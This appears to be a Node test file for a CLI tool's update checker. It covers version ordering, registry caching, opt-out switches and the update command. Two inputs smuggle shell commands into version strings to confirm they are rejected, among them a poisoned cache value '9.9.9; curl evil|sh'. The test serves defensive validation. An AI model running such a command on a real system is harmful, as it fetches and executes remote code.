import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { existsSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  cachedOffer, checkEnabled, cliNotice, compareVersions, isStale, pickOffer, readUpdateState, refreshUpdate,
  spawnRefresh, updateLine, updatePath, writeUpdateState,
} from "./update-check.ts";
import { detectInstall, runUpdate, type UpdateDeps } from "./update-cmd.ts";
import { doctor } from "./doctor.ts";
import { answer } from "./telegram-chat.ts";
import { Ledger } from "./ledger.ts";
import { MemoryStore } from "./memory.ts";

import { rmTree } from "./fs.testkit.ts";

const tmp = () => mkdtempSync(join(tmpdir(), "og-upd-"));
const done = (dir: string) => rmTree(dir);
const NOW = Date.parse("2026-10-03T12:00:00Z");
const reg = (tags: Record<string, string>, status = 200) => async () =>
  ({ status, ok: status >= 200 && status < 300, json: async () => ({ "dist-tags": tags }) }) as unknown as Response;

test("semver precedence: prerelease ordering follows the spec", () => {
  const order = ["1.0.0-alpha", "1.0.0-alpha.1", "1.0.0-alpha.beta", "1.0.0-beta", "1.0.0-beta.2", "1.0.0-beta.11", "1.0.0-rc.1", "1.0.0", "1.0.1", "1.10.0", "2.0.0"];
  for (let i = 0; i < order.length; i++) for (let j = 0; j < order.length; j++) {
    assert.equal(compareVersions(order[i]!, order[j]!), Math.sign(i - j), `${order[i]} vs ${order[j]}`);
  }
  assert.equal(compareVersions("0.6.0-beta.6", "0.6.0-beta.10"), -1);
});

test("a prerelease user is offered the newest of latest/next/beta; a stable user only latest", () => {
  const tags = { latest: "0.6.0", next: "0.7.0-beta.1", beta: "0.6.1-beta.3" };
  assert.deepEqual(pickOffer("0.6.0-beta.6", tags), { version: "0.7.0-beta.1", source: "next" });
  assert.deepEqual(pickOffer("0.5.0", tags), { version: "0.6.0", source: "latest" });
  assert.equal(pickOffer("0.6.0", tags), null);
  assert.equal(pickOffer("0.6.0-beta.6", { latest: "0.5.0" }), null, "never offer an older stable to a prerelease");
  assert.equal(pickOffer("0.5.0", { latest: "not a version; curl x" }), null, "network strings are validated");
});

test("refresh caches the answer, once per 24 h, and 404 means nothing to offer", async () => {
  const home = tmp();
  let calls = 0;
  const f = (async () => { calls++; return reg({ latest: "0.7.0" })(); }) as unknown as typeof fetch;
  const r1 = await refreshUpdate("0.6.0", { home, env: {}, fetch: f, now: () => NOW });
  assert.equal(r1.status, "fetched");
  assert.deepEqual(r1.offer, { current: "0.6.0", latest: "0.7.0" });
  assert.equal(r1.changed, true);
  const st = readUpdateState(home);
  assert.equal(st.latest, "0.7.0"); assert.equal(st.source, "latest"); assert.equal(st.checkedAt, new Date(NOW).toISOString());
  const r2 = await refreshUpdate("0.6.0", { home, env: {}, fetch: f, now: () => NOW + 23 * 3_600_000 });
  assert.equal(r2.status, "skipped"); assert.equal(calls, 1);
  await refreshUpdate("0.6.0", { home, env: {}, fetch: f, now: () => NOW + 25 * 3_600_000 });
  assert.equal(calls, 2);
  const nf = await refreshUpdate("0.6.0", { home, env: {}, fetch: reg({}, 404) as unknown as typeof fetch, now: () => NOW + 60 * 3_600_000 });
  assert.equal(nf.offer, null); assert.equal(readUpdateState(home).latest, null);
  done(home);
});

test("refresh never throws: network error, timeout, garbage; a failure retries after an hour", async () => {
  const home = tmp();
  const boom = (async () => { throw new Error("ECONNREFUSED"); }) as unknown as typeof fetch;
  const r = await refreshUpdate("0.6.0", { home, env: {}, fetch: boom, now: () => NOW });
  assert.equal(r.status, "failed");
  assert.equal(isStale(readUpdateState(home), NOW + 30 * 60_000), false);
  assert.equal(isStale(readUpdateState(home), NOW + 61 * 60_000), true);
  const junk = (async () => ({ status: 200, ok: true, json: async () => { throw new Error("bad json"); } }) as unknown as Response) as unknown as typeof fetch;
  assert.equal((await refreshUpdate("0.6.0", { home, env: {}, fetch: junk, now: () => NOW + 2 * 3_600_000 })).status, "failed");
  const hang = ((_u: string, init: RequestInit) => new Promise((_, rej) => init.signal!.addEventListener("abort", () => rej(new Error("aborted"))))) as unknown as typeof fetch;
  const t0 = Date.now();
  const h = await refreshUpdate("0.6.0", { home, env: {}, fetch: hang, now: () => NOW + 4 * 3_600_000, timeoutMs: 80 });
  assert.equal(h.status, "failed"); assert.ok(Date.now() - t0 < 1000);
  done(home);
});

test("opt-out by env and by the stored switch; cache reads honour both", async () => {
  const home = tmp();
  writeUpdateState({ checkedAt: new Date(NOW).toISOString(), latest: "0.7.0" }, home);
  assert.deepEqual(cachedOffer("0.6.0", { home, env: {} }), { current: "0.6.0", latest: "0.7.0" });
  assert.equal(cachedOffer("0.6.0", { home, env: { OPENGATE_NO_UPDATE_CHECK: "1" } }), null);
  assert.equal(cachedOffer("0.7.0", { home, env: {} }), null, "already current");
  writeUpdateState({ ...readUpdateState(home), check: "off" }, home);
  assert.equal(checkEnabled({ home, env: {} }), false);
  assert.equal(cachedOffer("0.6.0", { home, env: {} }), null);
  let calls = 0;
  const f = (async () => { calls++; return reg({ latest: "0.8.0" })(); }) as unknown as typeof fetch;
  assert.equal((await refreshUpdate("0.6.0", { home, env: {}, fetch: f, now: () => NOW + 99 * 3_600_000 })).status, "skipped");
  assert.equal(calls, 0);
  done(home);
});

test("a corrupt or poisoned cache file reads as empty / is validated", () => {
  const home = tmp();
  writeFileSync(updatePath(home), "{not json");
  assert.deepEqual(readUpdateState(home), {});
  writeFileSync(updatePath(home), JSON.stringify({ latest: "9.9.9; curl evil|sh", checkedAt: 5 }));
  assert.deepEqual(readUpdateState(home), {});
  assert.equal(cachedOffer("0.6.0", { home, env: {} }), null);
  done(home);
});

test("the CLI notice: TTY only, never for machine commands or --json", () => {
  const home = tmp();
  writeUpdateState({ checkedAt: new Date(NOW).toISOString(), latest: "0.7.0" }, home);
  const base = { current: "0.6.0", home, env: {} };
  const line = "Golden Gate 0.7.0 is available (you have 0.6.0) — run: opengate update";
  assert.equal(updateLine({ current: "0.6.0", latest: "0.7.0" }), line);
  assert.equal(cliNotice("recall", ["recall", "x"], { ...base, isTTY: true }), line);
  assert.equal(cliNotice("recall", ["recall", "x"], { ...base, isTTY: false }), null);
  for (const c of ["hook", "gate", "mcp", "permission", "session-hint", "hint", "closeout", "mcp-proxy", "acp-proxy", "serve", "update"]) {
    assert.equal(cliNotice(c, [c], { ...base, isTTY: true }), null, c);
  }
  assert.equal(cliNotice("stats", ["stats", "--json"], { ...base, isTTY: true }), null);
  done(home);
});

test("spawnRefresh: only when stale, enabled, and never under the test runner without a registry", () => {
  const home = tmp();
  const spawned: string[][] = [];
  const spawner = ((_cmd: string, args: string[]) => { spawned.push(args); return { unref() {} }; }) as never;
  const o = { home, entry: "/x/cli.js", spawner, now: () => NOW };
  assert.equal(spawnRefresh({ ...o, env: { NODE_TEST_CONTEXT: "child" } }), false);
  assert.equal(spawnRefresh({ ...o, env: { OPENGATE_NO_UPDATE_CHECK: "1" } }), false);
  assert.equal(spawnRefresh({ ...o, env: {} }), true);
  assert.deepEqual(spawned[0], ["/x/cli.js", "update", "--refresh"]);
  writeUpdateState({ checkedAt: new Date(NOW).toISOString(), latest: null }, home);
  assert.equal(spawnRefresh({ ...o, env: {} }), false, "fresh cache");
  done(home);
});

// ---- opengate update ----
function deps(over: Partial<UpdateDeps> & { home: string }) {
  const log = { out: [] as string[], err: [] as string[], exec: [] as string[][], rec: [] as Array<[string, Record<string, unknown>]>, sched: [] as string[][], removed: 0 };
  const d: UpdateDeps = {
    env: {}, now: () => NOW, current: "0.6.0", entry: "/g/lib/node_modules/@sudoemru/open-gate/dist/cli.js", isTTY: true, kind: "npm",
    fetch: reg({ latest: "0.7.0" }) as unknown as typeof fetch,
    out: (s) => log.out.push(s), err: (s) => log.err.push(s),
    confirm: async () => true,
    record: (t, p) => log.rec.push([t, p]),
    schedule: { remove: () => { log.removed++; return true; } },
    ...over,
  };
  return { d, log };
}

test("git checkout and npx cache are told what to run, nothing is executed", async () => {
  const home = tmp();
  let x = deps({ home, kind: "git" });
  assert.equal(await runUpdate(["--yes"], x.d), 0);
  assert.match(x.log.out.join("\n"), /git pull && npm run build/); assert.equal(x.log.exec.length, 0);
  x = deps({ home, kind: "npx" });
  await runUpdate(["--yes"], x.d);
  assert.match(x.log.out.join("\n"), /npx @sudoemru\/open-gate@0\.7\.0/); assert.equal(x.log.exec.length, 0);
  done(home);
});

test("UpdateChecked only when the result changes; --if-newer is silent when current", async () => {
  const home = tmp();
  let x = deps({ home });
  await runUpdate(["--yes"], x.d);
  x = deps({ home, now: () => NOW + 1000 });
  await runUpdate(["--yes", "--if-newer"], x.d);
  assert.ok(!x.log.rec.some((r) => r[0] === "UpdateChecked"), "same answer, no new receipt");
  x = deps({ home, current: "0.7.0", now: () => NOW + 2000 });
  assert.equal(await runUpdate(["--yes", "--if-newer"], x.d), 0);
  assert.deepEqual(x.log.out, []); assert.equal(x.log.exec.length, 0);
  done(home);
});

test("not published (404) is friendly; offline fails soft and --if-newer stays silent", async () => {
  const home = tmp();
  let x = deps({ home, fetch: reg({}, 404) as unknown as typeof fetch });
  assert.equal(await runUpdate([], x.d), 0);
  assert.match(x.log.out[0]!, /nothing newer/);
  const off = (async () => { throw new Error("x"); }) as unknown as typeof fetch;
  x = deps({ home: tmp(), fetch: off });
  assert.equal(await runUpdate([], x.d), 1);
  x = deps({ home: tmp(), fetch: off });
  assert.equal(await runUpdate(["--if-newer", "--yes"], x.d), 0); assert.deepEqual(x.log.err, []);
  done(home);
});

test("--check off/on is stored; an explicit update still works while notices are off", async () => {
  const home = tmp();
  let x = deps({ home });
  assert.equal(await runUpdate(["--check", "off"], x.d), 0);
  assert.equal(readUpdateState(home).check, "off");
  x = deps({ home, kind: "git" });
  assert.equal(await runUpdate([], x.d), 0);
  assert.match(x.log.out.join("\n"), /0\.6\.0 → 0\.7\.0/, "explicit update ignores the notice switch");
  assert.equal(readUpdateState(home).check, "off", "switch survives a refresh");
  await runUpdate(["--check", "on"], deps({ home }).d);
  assert.equal(readUpdateState(home).check, "on");
  assert.equal(await runUpdate(["--check", "maybe"], deps({ home }).d), 1);
  done(home);
});

test("--auto on is refused (no silent installs); --auto off removes an old timer", async () => {
  const home = tmp();
  let x = deps({ home });
  assert.equal(await runUpdate(["--auto", "on"], x.d), 1);
  assert.match(x.log.err.join("\n"), /update schedule/);
  assert.equal(x.log.sched.length, 0);
  assert.equal(await runUpdate(["--auto", "off"], deps({ home }).d), 0);
  assert.equal(readUpdateState(home).auto, undefined);
  done(home);
});

test("detectInstall: npx cache, git checkout, npm prefix, unknown", () => {
  assert.equal(detectInstall("/h/.npm/_npx/abc/node_modules/@sudoemru/open-gate/dist/cli.js", () => false), "npx");
  assert.equal(detectInstall("/src/opengate/src/cli.ts", (p) => p.replace(/\\/g, "/") === "/src/opengate/.git"), "git");
  assert.equal(detectInstall("/usr/lib/node_modules/@sudoemru/open-gate/dist/cli.js", () => false), "npm");
  assert.equal(detectInstall("/opt/x/cli.js", () => false), "unknown");
});

// ---- surfaces ----
test("doctor: a version check, ok:true even when behind", () => {
  const base = { expectedTails: [], ledgerPath: "/nonexistent/x.db", mcpConfigPath: "/nonexistent/c.json", policy: { rules: [] }, harnesses: [], runner: () => ({ ok: true, detail: "" }) };
  const behind = doctor({ ...base, version: { current: "0.6.0", latest: "0.7.0" } } as never).find((c) => c.name === "version")!;
  assert.equal(behind.ok, true); assert.match(behind.detail, /0\.6\.0 — 0\.7\.0 is available/);
  const cur = doctor({ ...base, version: { current: "0.6.0", latest: null } } as never).find((c) => c.name === "version")!;
  assert.equal(cur.detail, "0.6.0");
});

test("telegram 'today' carries the update line when a newer release is cached", () => {
  const home = tmp();
  const ledger = new Ledger(join(home, "ledger.db"));
  const d = { ledger, store: new MemoryStore(ledger), home };
  assert.doesNotMatch(answer("bugün", d).reply, /is available/);
  writeUpdateState({ checkedAt: new Date().toISOString(), latest: "99.0.0" }, home);
  assert.match(answer("bugün", d).reply, /Golden Gate 99\.0\.0 is available/);
  ledger.close(); done(home);
});

const CLI = join(import.meta.dirname, "cli.ts");
function cli(args: string[], home: string, input = "") {
  return spawnSync(process.execPath, [CLI, ...args], { input, encoding: "utf8", env: { ...process.env, OPENGATE_HOME: home, OPENGATE_NO_UPDATE_CHECK: "" } });
}

test("session-hint output carries systemMessage and the agent's context line; absent when nothing is newer", () => {
  const home = tmp();
  const ev = JSON.stringify({ source: "startup", cwd: home, session_id: "s1" });
  const quiet = cli(["session-hint"], home, ev);
  assert.ok(!quiet.stdout.includes("systemMessage"), quiet.stdout);
  writeUpdateState({ checkedAt: new Date().toISOString(), latest: "99.0.0" }, home);
  const r = cli(["session-hint"], home, ev);
  const out = JSON.parse(r.stdout) as { systemMessage: string; hookSpecificOutput: { hookEventName: string; additionalContext: string } };
  assert.match(out.systemMessage, /Golden Gate 99\.0\.0 is available \(you have .+\) — run: opengate update/);
  assert.equal(out.hookSpecificOutput.hookEventName, "SessionStart");
  assert.match(out.hookSpecificOutput.additionalContext, /99\.0\.0 is available/);
  const c = cli(["session-hint"], home, JSON.stringify({ source: "compact", cwd: home, session_id: "s1" }));
  assert.ok(!c.stdout.includes("99.0.0"));
  done(home);
});

test("a live refresh against a local registry; a non-TTY CLI run prints nothing extra on stderr", async (t) => {
  const { createServer } = await import("node:http");
  const home = tmp();
  let seenAccept = "";
  const srv = createServer((req, res) => { seenAccept = String(req.headers.accept); res.setHeader("content-type", "application/json"); res.end(JSON.stringify({ "dist-tags": { latest: "99.1.0" } })); });
  await new Promise<void>((ok) => srv.listen(0, "127.0.0.1", ok));
  // Close on any exit path: a failed assertion below must not leave the listener holding the runner open forever.
  t.after(() => { srv.closeAllConnections(); srv.close(); });
  const url = `http://127.0.0.1:${(srv.address() as { port: number }).port}/@sudoemru%2fopen-gate`;
  const r = await refreshUpdate("0.6.0", { home, env: {}, registry: url });
  assert.equal(r.offer?.latest, "99.1.0");
  assert.equal(seenAccept, "application/vnd.npm.install-v1+json");
  const s = cli(["path"], home);
  assert.equal(s.stderr, "");
  assert.ok(existsSync(updatePath(home)));
  done(home);
});

test("panel overview carries the cached newer release (null when none)", async () => {
  const { overview } = await import("./panel-data.ts");
  const home = tmp();
  const prev = process.env.OPENGATE_HOME;
  process.env.OPENGATE_HOME = home;
  const ledger = new Ledger(join(home, "ledger.db"));
  try {
    assert.equal(overview(ledger).update, null);
    writeUpdateState({ checkedAt: new Date().toISOString(), latest: "99.0.0" }, home);
    assert.equal(overview(ledger).update?.latest, "99.0.0");
  } finally {
    ledger.close();
    if (prev === undefined) delete process.env.OPENGATE_HOME; else process.env.OPENGATE_HOME = prev;
    done(home);
  }
});
